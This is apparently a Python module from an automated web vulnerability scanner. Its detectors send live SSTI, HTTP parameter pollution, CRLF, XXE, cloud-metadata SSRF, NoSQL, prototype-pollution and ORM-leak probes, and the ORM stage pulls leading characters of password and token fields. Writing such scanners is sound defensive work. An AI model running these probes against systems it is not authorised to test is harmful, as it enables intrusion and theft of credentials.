"""Deep-scan stage family: injection.

Carved out of ``orchestrator.py``. Self-contained ``_stage_*`` detectors — see
``deepscan.contract`` for the return contract. Pulled into the orchestrator via
``from .stages.injection import *`` (hence the explicit ``__all__``).
"""
from __future__ import annotations

import hashlib
import json
import logging
import time
from typing import TYPE_CHECKING, Optional
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

import httpx

from ...models import Evidence, Finding, FindingStatus, OracleType, Severity

if TYPE_CHECKING:  # avoid import cycles at runtime
    from ...models import ScanJob

from ..constants import *  # noqa: F401,F403
from ..findings import *  # noqa: F401,F403
from ..helpers import *  # noqa: F401,F403

logger = logging.getLogger("leo.deepscan.stages.injection")

__all__ = [
    '_stage_ssti',
    '_stage_hpp',
    '_stage_crlf_injection',
    '_stage_xxe_probe',
    '_stage_ssrf_post_body',
    '_stage_nosql',
    '_stage_proto_pollution',
    '_stage_orm_leak',
]


async def _stage_ssti(
    job: "ScanJob", endpoint_map
) -> tuple[list[Finding], dict]:
    """Probe URL/query parameters for Server-Side Template Injection (SSTI).

    SSTI is a CRITICAL vulnerability that often leads to Remote Code Execution (RCE)
    via template engine built-ins (e.g., ``{{config.__class__.__init__.__globals__}}``
    in Jinja2 or ``{{7*7}}`` to confirm execution).

    Strategy (zero-FP oracle):
    1. For each GET endpoint with query parameters, replace each param value with an
       SSTI math payload (e.g., ``{{7*7}}``).
    2. If the server evaluates the template and returns the numeric result (``49``)
       without reflecting the literal payload, SSTI is confirmed.
    3. A confirmed match → CRITICAL finding with the engine hint from the matched payload.

    Read-only: no side-effects beyond injecting a math expression into URL params.
    Only fires against parameterised GET endpoints found in the surface.
    """
    from urllib.parse import urlparse, urlunparse

    get_eps = [
        e for e in endpoint_map.endpoints
        if e.method.upper() == "GET" and e.examples
    ]
    if not get_eps:
        return [], {"ok": True, "skipped": "no parameterized endpoints", "findings": 0}

    findings: list[Finding] = []
    probed = 0
    confirmed_params: set[str] = set()

    async with httpx.AsyncClient(
        follow_redirects=True, timeout=8.0, verify=False  # noqa: S501
    ) as client:
        for ep in get_eps[:_SSTI_MAX_ENDPOINTS]:
            url = ep.examples[0]
            parsed = urlparse(url)
            params = parse_qsl(parsed.query, keep_blank_values=True)
            if not params:
                continue
            for payload, expected, engine_hint in _SSTI_PAYLOADS:
                # Try each param in turn (not all at once — isolate per param).
                for param_name, param_val in params:
                    probe_params = dict(params)
                    probe_params[param_name] = payload
                    probe_url = urlunparse(
                        parsed._replace(query=urlencode(list(probe_params.items())))
                    )
                    dedup_key = f"{probe_url}:{param_name}:{payload}"
                    if dedup_key in confirmed_params:
                        continue
                    try:
                        resp = await client.get(
                            probe_url,
                            headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"},
                            timeout=8.0,
                        )
                    except Exception:
                        logger.debug("suppressed exception", exc_info=True)
                        continue
                    probed += 1
                    body = resp.text
                    # Oracle: expected result present AND original literal NOT present.
                    result_present = expected in body
                    literal_not_reflected = payload not in body
                    if not (result_present and literal_not_reflected):
                        continue
                    # SSTI confirmed.
                    confirmed_params.add(dedup_key)
                    findings.append(Finding(
                        scanner="ssti",
                        category="injection",
                        target=job.target,
                        host=urlparse(url).hostname or "",
                        endpoint=url,
                        name=f"Server-Side Template Injection (SSTI) via ?{param_name}=",
                        description=(
                            f"Parameter '{param_name}' on {url!r} evaluates the template "
                            f"payload `{payload}` → result `{expected}` appears in response "
                            f"(engine hint: {engine_hint}). SSTI at this severity typically "
                            "leads directly to Remote Code Execution via template engine "
                            "built-ins (e.g., reading /etc/passwd, spawning a shell). "
                            "No authentication was required to trigger the injection."
                        ),
                        severity=Severity.CRITICAL,
                        cvss=9.8,
                        tags=["ssti", "rce", "injection", "a03", "template-engine"],
                        remediation=(
                            "Never pass user-controlled data to a template engine's render "
                            "function. Use sandboxed template rendering (Jinja2 SandboxedEnv). "
                            "If the parameter must accept user data, validate/escape it before "
                            "rendering. Consider migrating to a logic-less template engine."
                        ),
                        raw={
                            "url": url,
                            "param": param_name,
                            "payload": payload,
                            "expected": expected,
                            "engine_hint": engine_hint,
                            "probe_url": probe_url,
                        },
                        oracle_type=OracleType.CONTENT,
                        finding_status=FindingStatus.CONFIRMED,
                    ))
                    break  # one finding per endpoint param is enough

    return findings, {
        "ok": True,
        "probed": probed,
        "findings": len(findings),
    }
async def _stage_hpp(
    job: "ScanJob", endpoint_map
) -> tuple[list[Finding], dict]:
    """HTTP Parameter Pollution — duplicate param name injection.

    Some backends (PHP ``$_GET``, Express with ``qs``, Rails, Django) accept the first
    *or* last value when a query parameter appears twice. WAF rules often check only the
    first occurrence, so ``?role=user&role=admin`` may bypass an ACL check while the
    back-end promotes the caller to admin.

    Detection strategy (zero-FP, read-only):
    1. For each GET endpoint with at least one query parameter, send:
       a. Baseline: normal URL.
       b. Probe:    same URL with every param duplicated (value ``vulnscan-hpp-probe``
                    appended as a second instance of the same key).
    2. Oracle: if the probe response body is *substantially different* from baseline
       *and* the probe value appears in the response, the server handled the second
       occurrence differently — HPP confirmed.

    Severity: MEDIUM (potential WAF/ACL bypass; requires chaining for impact).
    """
    get_eps = [
        e for e in endpoint_map.endpoints
        if e.method.upper() == "GET" and e.examples
    ]
    if not get_eps:
        return [], {"ok": True, "skipped": "no GET endpoints", "findings": 0}

    from urllib.parse import urlparse, urlunparse

    hpp_probe_val = "vulnscan-hpp-probe-8472"
    findings: list[Finding] = []
    probed = 0

    async with httpx.AsyncClient(
        follow_redirects=True, timeout=8.0, verify=False  # noqa: S501
    ) as client:
        for ep in get_eps[:_HPP_MAX_ENDPOINTS]:
            url = ep.examples[0]
            parsed = urlparse(url)
            params = parse_qsl(parsed.query, keep_blank_values=True)
            if not params:
                continue
            # Build probe URL: each param gets a second copy with the probe value.
            probe_params = list(params)
            for key, _ in params:
                probe_params.append((key, hpp_probe_val))
            probe_url = urlunparse(
                parsed._replace(query=urlencode(probe_params))
            )
            try:
                base_resp = await client.get(
                    url,
                    headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"},
                    timeout=8.0,
                )
                probe_resp = await client.get(
                    probe_url,
                    headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"},
                    timeout=8.0,
                )
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
                continue
            probed += 1
            if probe_resp.status_code not in (200, 201):
                continue
            # Oracle: probe value reflected AND response changed meaningfully.
            probe_in_body = hpp_probe_val in probe_resp.text
            # Length-based change heuristic (simple, no difflib dependency).
            base_len = max(len(base_resp.text), 1)
            probe_len = max(len(probe_resp.text), 1)
            ratio = min(base_len, probe_len) / max(base_len, probe_len)
            bodies_differ = ratio < _HPP_DIFFERENTIAL_THRESHOLD or (
                base_resp.status_code != probe_resp.status_code
            )
            if not (probe_in_body and bodies_differ):
                continue
            # Confirmed: injected probe value reflected and response changed.
            param_names = ", ".join(k for k, _ in params)
            findings.append(Finding(
                scanner="hpp",
                category="injection",
                target=job.target,
                host=urlparse(url).hostname or "",
                endpoint=url,
                name=f"HTTP parameter pollution at {urlparse(url).path}",
                description=(
                    f"Duplicating query parameters ({param_names}) in a GET to "
                    f"{url!r} changes the response (status or body) and the probe value "
                    f"'{hpp_probe_val}' appears in the output. This indicates the server "
                    "processes duplicate parameters differently from its first value, which "
                    "attackers can exploit to inject an alternate parameter value past WAF "
                    "filters (e.g., bypass an ACL check or inject a forged value accepted by "
                    "the backend but not inspected by the WAF)."
                ),
                severity=Severity.MEDIUM,
                cvss=5.3,
                tags=["hpp", "parameter-pollution", "waf-bypass", "a05"],
                remediation=(
                    "Reject or canonicalise requests with duplicate parameter names at "
                    "the application layer. If using a WAF, ensure it is configured to "
                    "inspect ALL occurrences of duplicated params, not just the first."
                ),
                raw={
                    "url": url,
                    "probe_url": probe_url,
                    "params": param_names,
                    "probe_val": hpp_probe_val,
                    "base_status": base_resp.status_code,
                    "probe_status": probe_resp.status_code,
                },
                oracle_type=OracleType.DIFFERENTIAL,
                finding_status=FindingStatus.CONFIRMED,
            ))

    return findings, {
        "ok": True,
        "probed": probed,
        "findings": len(findings),
    }
async def _stage_crlf_injection(
    job: "ScanJob", endpoint_map
) -> tuple[list[Finding], dict]:
    """Probe parameterized URLs for CRLF injection into HTTP response headers.

    For each parameterized GET URL substitutes ``%0d%0aX-Injected-By-VulnScan: 1``
    (and variant encodings) into each parameter value. A finding is emitted only when
    the response headers contain ``X-Injected-By-VulnScan`` — the server must have
    actively serialized the CRLF payload into its headers (zero-FP oracle).

    CRLF injection allows header splitting (injecting arbitrary response headers,
    including Set-Cookie to fix a session or Location to hijack a redirect) and is
    a prerequisite for HTTP response splitting / cache-poisoning attacks.
    """
    from urllib.parse import parse_qs

    param_urls = [
        e.examples[0]
        for e in endpoint_map.endpoints
        if e.method.upper() == "GET" and e.examples and "?" in e.examples[0]
    ]
    if not param_urls:
        return [], {"ok": True, "skipped": "no parameterized GET endpoints", "findings": 0}

    findings: list[Finding] = []
    probed = 0
    seen: set[str] = set()
    marker_lower = _CRLF_MARKER.lower()
    headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36", "Accept": "*/*"}

    async with httpx.AsyncClient(
        follow_redirects=False, timeout=8.0, verify=False  # noqa: S501
    ) as client:
        for url in param_urls:
            if probed >= _MAX_CRLF_PROBE_URLS:
                break
            parts = urlparse(url)
            try:
                qp = parse_qs(parts.query, keep_blank_values=True)
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
                continue
            if not qp:
                continue
            # Try each parameter, one at a time.
            for param in list(qp.keys()):
                key = f"{parts.scheme}://{parts.netloc}{parts.path}?{param}"
                if key in seen:
                    continue
                seen.add(key)
                for payload in _CRLF_PAYLOADS:
                    injected_value = f"vulnscan{payload}{_CRLF_MARKER}: 1"
                    new_q = {k: v[0] for k, v in qp.items()}
                    new_q[param] = injected_value
                    probe_url = urlunparse(
                        parts._replace(query=urlencode(new_q))
                    )
                    try:
                        resp = await client.get(probe_url, headers=headers, timeout=8.0)
                    except Exception:
                        logger.debug("suppressed exception", exc_info=True)
                        continue
                    probed += 1
                    # Oracle: the injected marker appears as a response header key.
                    if any(marker_lower in h.lower() for h in resp.headers):
                        host = parts.hostname or ""
                        findings.append(Finding(
                            scanner="crlf_injection",
                            category="injection",
                            target=job.target,
                            host=host,
                            endpoint=url,
                            name=f"CRLF injection on '{param}' parameter ({parts.path})",
                            description=(
                                f"GET {parts.path}?{param}=vulnscan{payload}{_CRLF_MARKER}: 1 "
                                f"causes the server to include '{_CRLF_MARKER}' as a "
                                "response header. An attacker can inject arbitrary response "
                                "headers (Set-Cookie to hijack sessions, Location for redirect "
                                "hijacking, X-Content-Type-Options bypass) and — on vulnerable "
                                "proxy/cache layers — perform HTTP response splitting or cache "
                                "poisoning."
                            ),
                            severity=Severity.HIGH,
                            cvss=Severity.HIGH.baseline_cvss,
                            tags=["crlf-injection", "header-injection", "a03", "response-splitting"],
                            remediation=(
                                "Sanitize all user-supplied input before reflecting it in response "
                                "headers. Encode or reject line-feed (LF/CR) characters in any "
                                "value that flows into a response header field."
                            ),
                            raw={"param": param, "payload": payload, "url": probe_url},
                            oracle_type=OracleType.CONTENT,
                            finding_status=FindingStatus.CONFIRMED,
                        ))
                        break  # confirmed for this param; move to next param

    return findings, {
        "ok": True,
        "probed": probed,
        "findings": len(findings),
        "param_urls_scanned": len(param_urls),
    }
async def _stage_xxe_probe(
    job: "ScanJob", endpoint_map, *, oast_client: Optional[object] = None
) -> tuple[list[Finding], dict]:
    """XXE via POST/PUT endpoints: DOCTYPE with file:///etc/passwd external entity.

    Deterministic oracle: if /etc/passwd content appears in the response body, the
    XML parser expanded our external entity — CRITICAL (arbitrary file read / SSRF).
    With an OAST collector, a URL that doesn't reflect additionally gets a blind/OOB
    attempt (external entity pointing at the collector) — a parser that resolves
    entities without ever echoing the result still confirms via callback.
    Sends only to write endpoints (POST/PUT), bounded to 20 paths. Active probe —
    sends XML bodies.
    """
    from ...gapdetect import detect_xxe

    write_endpoints: list[str] = []
    seen: set[str] = set()
    for e in endpoint_map.endpoints:
        if e.method.upper() not in ("POST", "PUT") or not e.examples:
            continue
        url = e.examples[0]
        if url not in seen:
            seen.add(url)
            write_endpoints.append(url)

    if not write_endpoints:
        return [], {
            "ok": True,
            "skipped": "no POST/PUT endpoints in surface",
            "findings": 0,
        }

    findings = await detect_xxe(write_endpoints, max_endpoints=20, oast=oast_client)
    return findings, {
        "ok": True,
        "endpoints_probed": min(len(write_endpoints), 20),
        "findings": len(findings),
    }
async def _stage_ssrf_post_body(
    job: "ScanJob", endpoint_map, *, oast_client: Optional[object] = None,
    role_manager=None, target_roles: Optional[list] = None,
) -> tuple[list[Finding], dict]:
    """SSRF via POST body fields named url/callback/webhook/redirect/src.

    Complements the GET-param SSRF stage: injects an internal probe URL into JSON
    POST body fields with URL-like names. Oracle 1: error message mentions the probe
    host/IP (server attempted the request), checked against a control-twin baseline.
    Oracle 2 (blind OAST): when oracle 1 misses, mints a per-field OAST token and
    confirms via an out-of-band callback — the metadata-IP probe never reaches our
    collector, so this is a separate request with the OAST domain as the payload.
    """
    import re as _re

    from ...oast import OastCorrelator

    _URL_FIELD_NAMES = (
        "url", "callback", "webhook", "redirect", "redirect_uri",
        "return_url", "returnUrl", "success_url", "failure_url",
        "src", "source", "target", "endpoint", "link", "uri",
        "image", "avatar", "thumbnail", "logo", "icon",
        "next", "to", "dest", "destination",
    )
    _PROBE_URLS = [
        "http://169.254.169.254/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://100.100.100.200/latest/meta-data/",
        "http://192.168.0.1/",
    ]
    # Markers that indicate the server tried to fetch our URL (SSRF confirmed).
    _SSRF_ERROR_MARKERS = (
        "169.254", "metadata", "connection refused", "failed to fetch",
        "could not connect", "invalid url", "max retries", "timeout",
        "getaddrinfo", "ECONNREFUSED", "ETIMEDOUT", "no route",
    )

    write_eps = [
        e for e in endpoint_map.endpoints
        if e.method.upper() in ("POST", "PUT", "PATCH") and e.examples
    ]
    if not write_eps:
        return [], {
            "ok": True, "skipped": "no POST/PUT/PATCH endpoints", "findings": 0,
        }

    probe_url = _PROBE_URLS[0]
    oast_correlator = OastCorrelator(oast_client) if oast_client is not None else None

    findings: list[Finding] = []
    probed = 0
    seen_templates: set[str] = set()
    baseline_cache: dict[str, str] = {}
    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    }

    # Pick an authed principal for endpoints that require one.
    _authed_role: Optional[str] = (target_roles[0] if target_roles else None)

    async def _post(url: str, ep, body: dict) -> "httpx.Response":
        """Route through role_manager when the endpoint is reachable only by auth."""
        reachable = getattr(ep, "reachable_by", [])
        use_auth = (role_manager is not None and _authed_role is not None
                    and reachable and "anonymous" not in reachable)
        if use_auth:
            return await role_manager.request_as(
                _authed_role, "POST", url,
                json=body, headers=headers,
                follow_redirects=False, timeout=8.0,
            )
        async with httpx.AsyncClient(
            follow_redirects=False, timeout=8.0, verify=False  # noqa: S501
        ) as _c:
            return await _c.post(url, json=body, headers=headers)

    for e in write_eps:
        tmpl = _re.sub(r"/\d+", "/{id}", e.path_template)
        if tmpl in seen_templates:
            continue
        if len(seen_templates) >= 30:
            break
        seen_templates.add(tmpl)
        url = e.examples[0]

        # Differential (control-twin) baseline: several markers (e.g. "metadata",
        # "timeout") are generic enough to appear on an ordinary page/SPA shell with
        # ZERO SSRF payload sent — confirmed live: "metadata" matched the bare
        # quick-offer.ru homepage itself (a <meta>/SEO-copy hit, not an error). A
        # marker only counts as evidence if the unmodified endpoint doesn't already
        # contain it. One baseline fetch per unique endpoint template, cached.
        if url not in baseline_cache:
            try:
                base_resp = await _post(url, e, {})
                baseline_cache[url] = (base_resp.text or "").lower()
            except Exception:
                baseline_cache[url] = ""
        baseline = baseline_cache[url]

        for field in _URL_FIELD_NAMES:
            probed += 1
            t0 = time.monotonic()
            try:
                resp = await _post(url, e, {field: probe_url})
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
                continue
            _elapsed = time.monotonic() - t0  # measured for a future timing oracle
            body_text = (resp.text or "").lower()
            # Oracle 1: error body mentions our probe host/IP — but not if the
            # UNMODIFIED endpoint already contains that marker (control-twin).
            if any(m in body_text and m not in baseline for m in _SSRF_ERROR_MARKERS):
                findings.append(_ssrf_post_body_finding(
                    url, field, probe_url, "error-disclosure", resp.status_code
                ))
                break
            # Oracle 2 (blind OAST): oracle 1's metadata-IP probe never reaches our
            # collector, so mint a fresh per-field token and send the OAST domain
            # as the payload instead — a callback proves the server made the
            # outbound request even when nothing is reflected in the response.
            if oast_correlator is not None:
                token, domain = oast_correlator.new_probe()
                oast_url = f"http://{domain}/"
                probed += 1
                try:
                    await _post(url, e, {field: oast_url})
                except Exception:
                    logger.debug("suppressed exception", exc_info=True)
                    continue
                interaction = await oast_correlator.confirm(token)
                if interaction is not None:
                    findings.append(_ssrf_post_body_finding(
                        url, field, oast_url, "oast-callback", resp.status_code,
                        oast_correlation_id=interaction.correlation_id,
                        oast_protocol=interaction.protocol,
                    ))
                    break

    return findings, {
        "ok": True,
        "endpoints_probed": len(seen_templates),
        "requests": probed,
        "findings": len(findings),
    }
async def _stage_nosql(
    job: "ScanJob", endpoint_map
) -> tuple[list[Finding], dict]:
    """NoSQL (MongoDB) operator injection on POST endpoints.

    Sends ``$ne``/``$gt``/``$regex`` operators in JSON bodies to POST endpoints.
    CRITICAL oracle: baseline returns 401/403, probe returns 200 + auth token
    (authentication bypass). MEDIUM oracle: MongoDB error strings leak in response.
    Active-gated (sends modified request bodies).
    """
    from ...gapdetect import detect_nosql

    post_eps = [
        e.examples[0] for e in endpoint_map.endpoints
        if e.method.upper() in ("POST", "PUT") and e.examples
    ]
    if not post_eps:
        return [], {"ok": True, "skipped": "no POST endpoints", "findings": 0}

    findings = await detect_nosql(post_eps, max_endpoints=30)
    return findings, {"ok": True, "findings": len(findings), "endpoints_probed": min(len(post_eps), 30)}
async def _stage_proto_pollution(
    job: "ScanJob", endpoint_map
) -> tuple[list[Finding], dict]:
    """Server-side prototype pollution via __proto__.json spaces trick.

    POSTs ``{"__proto__":{"json spaces":9}}`` to writable endpoints, then checks
    if subsequent JSON responses from GET endpoints become 9-space-indented.
    CRITICAL oracle: JSON indentation change (Express.js / Node.js backend).
    Active-gated (modifies server-side prototype state).
    """
    from ...gapdetect import detect_proto_pollution

    write_eps = [
        e.examples[0] for e in endpoint_map.endpoints
        if e.method.upper() in ("POST", "PUT", "PATCH") and e.examples
    ]
    read_eps = [
        e.examples[0] for e in endpoint_map.endpoints
        if e.method.upper() == "GET" and e.examples
    ]
    if not write_eps or not read_eps:
        return [], {"ok": True,
                    "skipped": "no write+read endpoint pair for pollution probe",
                    "findings": 0}

    findings = await detect_proto_pollution(write_eps, read_eps, max_write=15, max_read=5)
    return findings, {"ok": True, "findings": len(findings),
                      "write_endpoints": min(len(write_eps), 15),
                      "read_endpoints": min(len(read_eps), 5)}
# --- ORM leak: filter-traversal data extraction (PortSwigger Top-10 2025 #2) ------
# When an app unpacks user query params into an ORM filter (Django ``filter(**params)``,
# Prisma ``where``, Sequelize ops, Ransack ``q[]``), a client can reach fields it was
# never given — including ``password``/``token`` — via lookup operators, then extract
# them character-by-character with a boolean oracle (result-set size changes with the
# guessed prefix). ``_stage_orm_error_disclosure`` only catches the ERROR-message variant;
# this catches the exfiltration itself. Active-gated (many GET probes against one endpoint).
_ORM_SENSITIVE_FIELDS = ("password", "token", "api_key", "apikey", "secret",
                         "email", "ssn", "hash")
#: Per-framework lookup templates. ``{f}`` = field, value appended by the caller.
_ORM_LOOKUPS = (
    ("django", "{f}__startswith="),      # Django / Django-REST DjangoFilterBackend
    ("prisma", "where[{f}][startsWith]="),  # Prisma REST wrappers
    ("sequelize", "{f}[$like]="),        # Sequelize op injection (value gets %)
    ("ransack", "q[{f}_start]="),        # Rails Ransack
)
_ORM_ALPHABET = "abcdefghijklmnopqrstuvwxyz0123456789"
_ORM_NOMATCH = "zqxjk9nomatch7"          # a prefix no real value starts with
_ORM_MAX_ENDPOINTS = 6
_ORM_PROBE_BUDGET = 140                   # hard cap on total requests for the whole stage


def _orm_result_count(resp) -> Optional[int]:
    """A comparable cardinality for the response: JSON list length where possible, else
    body length. Returns None for a non-200 (an error is not a countable result set)."""
    if resp.status_code != 200:
        return None
    body = resp.text or ""
    try:
        data = json.loads(body)
    except Exception:
        return len(body)
    if isinstance(data, list):
        return len(data)
    if isinstance(data, dict):
        for key in ("results", "data", "items", "rows", "records", "objects"):
            v = data.get(key)
            if isinstance(v, list):
                return len(v)
    return len(body)


def _orm_list_endpoints(endpoint_map) -> list[str]:
    """GET endpoints that already carry a query string (the filter surface)."""
    out, seen = [], set()
    for e in endpoint_map.endpoints:
        if e.method.upper() != "GET" or not e.examples:
            continue
        url = e.examples[0]
        if "?" not in url or e.path_template in seen:
            continue
        seen.add(e.path_template)
        out.append(url)
    return out


async def _stage_orm_leak(
    job: "ScanJob", endpoint_map
) -> tuple[list[Finding], dict]:
    """Filter-traversal ORM leak: prove data extraction via a boolean size oracle.

    For each list endpoint: establish a baseline result count, then for each sensitive
    field try each framework's lookup operator. If a no-match prefix collapses the result
    set (filter is LIVE on that field) we escalate to a 2-character extraction — a first
    char whose prefix keeps results non-empty, then a second char confirming it — which
    proves real content is leaking, not a coincidental differential. Two confirmed chars →
    CRIT; a live filter on a sensitive field that won't extract → HIGH. Read-only GETs.
    """
    endpoints = _orm_list_endpoints(endpoint_map)
    if not endpoints:
        return [], {"ok": True, "skipped": "no query-bearing GET endpoints", "findings": 0}

    findings: list[Finding] = []
    probes = 0

    async with httpx.AsyncClient(
        follow_redirects=True, timeout=8.0, verify=False  # noqa: S501
    ) as client:
        hdrs = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"}

        def _url_with(base: str, frag: str, value: str) -> str:
            sep = "&" if "?" in base else "?"
            return f"{base}{sep}{frag}{value}"

        async def _count(base: str, frag: str, value: str) -> Optional[int]:
            nonlocal probes
            if probes >= _ORM_PROBE_BUDGET:
                return None
            probes += 1
            try:
                r = await client.get(_url_with(base, frag, value), headers=hdrs, timeout=8.0)
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
                return None
            return _orm_result_count(r)

        for base in endpoints[:_ORM_MAX_ENDPOINTS]:
            if probes >= _ORM_PROBE_BUDGET:
                break
            try:
                b = await client.get(base, headers=hdrs, timeout=8.0)
                probes += 1
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
                continue
            baseline = _orm_result_count(b)
            if baseline is None or baseline <= 0:
                continue  # need a non-empty baseline to see a filter collapse it

            for field in _ORM_SENSITIVE_FIELDS:
                hit = None
                for fw, tmpl in _ORM_LOOKUPS:
                    frag = tmpl.format(f=field)
                    nm = await _count(base, frag, _ORM_NOMATCH)
                    # Live filter = a no-match prefix strictly shrinks the result set.
                    if nm is None or nm >= baseline:
                        continue
                    # Filter is LIVE on a sensitive field. Try to EXTRACT 2 chars.
                    first = None
                    for c in _ORM_ALPHABET:
                        cnt = await _count(base, frag, c)
                        if cnt is not None and 0 < cnt <= baseline and cnt != nm:
                            first = c
                            break
                    second = None
                    if first is not None:
                        for c2 in _ORM_ALPHABET:
                            cnt = await _count(base, frag, first + c2)
                            if cnt is not None and cnt > 0:
                                second = c2
                                break
                    hit = {"framework": fw, "frag": frag, "nomatch": nm,
                           "first": first, "second": second}
                    break  # one live framework per field is enough

                if hit is None:
                    continue

                extracted = hit["first"] is not None and hit["second"] is not None
                url = _url_with(base, hit["frag"], (hit["first"] or "") + (hit["second"] or ""))
                fp = "orm-leak-" + hashlib.sha1(
                    f"{base}|{field}|{hit['framework']}".encode()).hexdigest()[:12]
                if extracted:
                    prefix = hit["first"] + hit["second"]
                    findings.append(Finding(
                        scanner="orm_leak", category="injection",
                        target=base, host=urlparse(base).hostname or "", endpoint=base,
                        name=f"ORM leak: '{field}' extracted via {hit['framework']} filter traversal",
                        description=(
                            f"The endpoint unpacks client query parameters into an ORM filter "
                            f"({hit['framework']} lookup operator). A no-match prefix collapses "
                            f"the result set from {baseline} rows to {hit['nomatch']}, and a "
                            f"boolean size oracle then extracts the '{field}' value "
                            f"character-by-character — the first two characters '{prefix}' were "
                            f"recovered here. An attacker can read '{field}' for every row "
                            "without ever being granted access to that column."
                        ),
                        severity=Severity.CRITICAL, cvss=9.1,
                        tags=["orm-leak", "injection", "data-extraction", "a03",
                              hit["framework"], field],
                        remediation=(
                            "Whitelist the exact fields and lookup operators allowed in "
                            "filter/search parameters; never splat user-supplied params into "
                            "an ORM filter(). Exclude sensitive columns from any query surface."
                        ),
                        raw={"endpoint": base, "field": field, "framework": hit["framework"],
                             "baseline": baseline, "nomatch_count": hit["nomatch"],
                             "extracted_prefix": prefix, "confirm_url": url},
                        oracle_type=OracleType.DIFFERENTIAL,
                        finding_status=FindingStatus.CONFIRMED,
                        fingerprint=fp,
                        evidence=Evidence(differential={
                            "baseline": str(baseline), "nomatch": str(hit["nomatch"]),
                            "extracted_prefix": prefix}),
                    ))
                else:
                    findings.append(Finding(
                        scanner="orm_leak", category="injection",
                        target=base, host=urlparse(base).hostname or "", endpoint=base,
                        name=f"ORM filter reaches sensitive field '{field}' ({hit['framework']})",
                        description=(
                            f"A {hit['framework']} lookup operator on the sensitive field "
                            f"'{field}' is accepted and applied (a no-match prefix shrank the "
                            f"result set from {baseline} to {hit['nomatch']}), so the field is "
                            "reachable through the query filter. Full character extraction was "
                            "not completed here — confirm manually — but the exposure of a "
                            "sensitive column to client-controlled filtering is itself the bug."
                        ),
                        severity=Severity.HIGH, cvss=7.5,
                        tags=["orm-leak", "injection", "a03", hit["framework"], field,
                              "unverified"],
                        remediation=(
                            "Whitelist filterable fields and operators; exclude sensitive "
                            "columns from the query surface."
                        ),
                        raw={"endpoint": base, "field": field, "framework": hit["framework"],
                             "baseline": baseline, "nomatch_count": hit["nomatch"]},
                        oracle_type=OracleType.DIFFERENTIAL,
                        finding_status=FindingStatus.POTENTIAL,
                        fingerprint=fp,
                    ))
                break  # one finding per endpoint — move to the next surface

    return findings, {"ok": True, "endpoints": min(len(endpoints), _ORM_MAX_ENDPOINTS),
                      "probes": probes, "findings": len(findings)}
